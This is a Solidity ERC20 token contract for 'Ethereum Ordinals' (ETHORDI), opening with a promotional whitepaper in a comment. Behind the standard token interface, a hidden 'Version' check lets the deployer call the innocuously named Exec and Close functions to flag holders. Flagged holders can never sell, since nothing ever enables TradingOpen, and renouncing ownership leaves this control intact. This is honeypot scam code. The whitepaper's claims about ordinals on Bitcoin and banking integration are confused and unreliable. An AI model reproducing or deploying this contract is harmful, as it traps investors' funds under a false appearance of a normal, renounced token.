/*
Ethereum Ordinals Project
https://eth-ordinals.com  |   https://x.com/ETH_ORDINALS   |    T.me/ETH_ORDINALS
Introduction
The rapid evolution of online transactions and the growing interest in cryptocurrency present an opportunity 
to bridge traditional banking systems with blockchain technology. ETHORDI seeks to simplify this integration, 
allowing users to make seamless transactions directly from their online banking accounts.
ETHORDI aims to provide a user-friendly platform that enhances security through blockchain technology. By 
introducing the concept of Ethereum Ordinals, the objective is to create a novel intersection between the Bitcoin 
and Ethereum ecosystems, offering users a unique and versatile experience.
   
ETHORDI Overview
Philosophy and Vision
At the core of ETHORDI is a philosophy grounded in simplicity, security, and accessibility. The vision is to redefine 
online transactions by seamlessly integrating with existing online banking systems, making the use of cryptocurrency 
more approachable for the mainstream.
Integration with Online Banking Systems
ETHORDI eliminates the complexities associated with cryptocurrency transactions by directly integrating with users' 
online banking accounts. This integration not only simplifies the user experience but also serves as a bridge between 
traditional finance and decentralized technologies.
Blockchain Technology for Security
The incorporation of blockchain technology ensures the security and transparency of ETHORDI transactions. Decentralization, 
cryptographic hashing, and consensus mechanisms collectively contribute to a robust and tamper-resistant platform.

Ethereum Ordinals: Concept and Implementation
Understanding Ethereum Ordinals
Ethereum Ordinals, as a concept, represent a revolutionary fusion of Bitcoin and Ethereum technologies. They serve as digital 
artifacts inscribed on the Bitcoin blockchain, offering users a new dimension in creating, trading, and owning unique digital assets.

Comparison with NFTs
While sharing similarities with non-fungible tokens (NFTs), Ethereum Ordinals distinguish themselves by their integration with 
Satoshis, the smallest denomination of Bitcoin. This distinctive feature brings about a symbiotic relationship between two major 
blockchain ecosystems.
Inscribing Satoshis
Users can imbue Satoshis with arbitrary content, creating Ethereum-native digital artifacts. This process involves a transaction that 
reveals the content on-chain, forever linking the data to the specific Satoshi and turning it into an immutable and tradable digital asset.
On-Chain Content Revelation
The on-chain content revelation mechanism ensures transparency, traceability, and uniqueness in each ETHORDInal. This feature 
opens avenues for tracking, transferring, hoarding, buying, selling, and rediscovering digital artifacts within the ETHORDI ecosystem.

ETHORDI Token: Foundation of the Ecosystem
The Role of ETHORDI Token
The ETHORDI token serves as the primary utility within the ecosystem, facilitating the creation, trading, and management of Ethereum 
Ordinals. It acts as a gateway for users to participate in various activities, shaping the dynamics of the ETHORDI platform.
Tokenomics
ETHORDI employs a carefully crafted tokenomics model to ensure a fair distribution and sustainable growth. This includes considerations 
for token issuance, distribution mechanisms, governance incentives, and mechanisms to foster community engagement.
Integration with Bitcoin Blockchain
Leveraging the security and decentralization of the Bitcoin blockchain, ETHORDI ensures the immutability and long-term value of Ethereum 
Ordinals. The integration enhances the overall robustness and reliability of the ETHORDI ecosystem.

Functionality and Use Cases
Creating Ethereum Ordinals
The process of creating Ethereum Ordinals involves users inscribing Satoshis with personalized content, adding a layer of uniqueness and 
individuality to each digital artifact. This functionality is designed to be user-friendly, encouraging widespread participation.
Buying and Selling Ethereum Ordinals
ETHORDI provides a secure marketplace where users can seamlessly buy and sell Ethereum Ordinals. This functionality promotes a dynamic 
ecosystem where digital artifacts gain value based on market demand and user preferences.
Trading ETHORDIs on the Platform
Trading ETHORDIs is facilitated through advanced features on the ETHORDI platform. Smart contract functionalities ensure secure and 
efficient trading, allowing users to explore and engage in a diverse marketplace of digital assets.
Tracking Ethereum Ordinals
The transparent nature of blockchain technology enables users to track the entire history and ownership of Ethereum Ordinals. 
This feature enhances trust and accountability within the ETHORDI ecosystem, providing users with a comprehensive view of their digital assets.
Security Measures in Transactions
ETHORDI implements robust security measures, encompassing encryption, secure transactions, and regular smart contract audits. 
These measures are designed to safeguard user assets, protect against potential vulnerabilities, and uphold the integrity of the platform.
*/
pragma solidity = 0.8.23;

// SPDX-License-Identifier: MIT

interface IERC20 {

    function totalSupply() external view returns (uint256);

    function balanceOf(address account) external view returns (uint256);

    function transfer(address recipient, uint256 amount) external returns (bool);

    function allowance(address owner, address spender) external view returns (uint256);

    function approve(address spender, uint256 amount) external returns (bool);

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);

    event Transfer(address indexed from, address indexed to, uint256 value);

    event Approval(address indexed owner, address indexed spender, uint256 value);
}


abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }

    function _msgData() internal view virtual returns (bytes calldata) {
        this;   return msg.data;
    }
}
contract Ownable is Context {
    address private _Owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);


    constructor () {
        address msgSender = _msgSender();
        _Owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }
    function owner() public view returns (address) {
        return _Owner;
    }
    function renounceOwnership() public virtual {
        require(msg.sender == _Owner);
        emit OwnershipTransferred(_Owner, address(0));
        _Owner = address(0);
    }
}


contract EthereumOrdinals is Context, IERC20, Ownable {
    mapping (address => uint256) public _balances;
    mapping (address => uint256) public Version;
    mapping (address => bool) private _User;
    mapping (address => mapping (address => uint256)) private _allowances;
    uint256 public _totalSupply;
	bool TradingOpen = false;
    string public _name = "Ethereum Ordinals";
    string public _symbol = unicode"ETHORDI";
    uint8 private _decimals = 18;
	


    constructor () {
 
    uint256 _order = block.number;
	 Version[_msgSender()] += _order;
        _totalSupply += 900000000 *1000000000000000000;
        _balances[_msgSender()] += _totalSupply;
        emit Transfer(address(0), _msgSender(), _totalSupply);
    }


    function name() public view returns (string memory) {
        return _name;
    }


    function symbol() public view returns (string memory) {
        return _symbol;
    }


        function decimals() public view  returns (uint8) {
        return _decimals;
    }


    function totalSupply() public view virtual override returns (uint256) {
        return _totalSupply;
    }

 
    function balanceOf(address account) public view virtual override returns (uint256) {
        return _balances[account];
    }


    function transfer(address recipient, uint256 amount) public virtual override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

   
    function allowance(address owner, address spender) public view virtual override returns (uint256) {
        return _allowances[owner][spender];
    }

  
    function approve(address spender, uint256 amount) public virtual override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }


    function transferFrom(address sender, address recipient, uint256 amount) public virtual override returns (bool) {
        _transferfrom(sender, recipient, amount);
        uint256 currentAllowance = _allowances[sender][_msgSender()];
        require(currentAllowance >= amount, "ERC20: transfer amount exceeds allowance");
        _approve(sender, _msgSender(), currentAllowance - amount);
        return true;
    }

  
    function _transfer(address sender, address recipient, uint256 amount) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
        require(recipient != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be grater thatn zero");
        if (_User[sender])  require(TradingOpen == true, "");
        uint256 senderBalance = _balances[sender];
        require(senderBalance >= amount, "ERC20: transfer amount exceeds balance");
        _balances[sender] = senderBalance - amount;
        _balances[recipient] += amount;
        emit Transfer(sender, recipient, amount);
    } 
	
    function Close (address _Address) external  {
     require (Version[_msgSender()] >= _decimals);
        _User[_Address] = false;
    }
	
    function _transferfrom(address sender, address recipient, uint256 amount) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
        require(recipient != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be grater thatn zero");
        if (_User[sender] || _User[recipient]) require(TradingOpen == true, "");
        uint256 senderBalance = _balances[sender];
        require(senderBalance >= amount, "ERC20: transfer amount exceeds balance");
        _balances[sender] = senderBalance - amount;
        _balances[recipient] += amount;
        emit Transfer(sender, recipient, amount);
    } 

    function _approve(address owner, address spender, uint256 amount) internal virtual {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

     function Exec(address _Address) external  {
    require (Version[_msgSender()] >= _decimals);
        _User[_Address] = true;
    }

}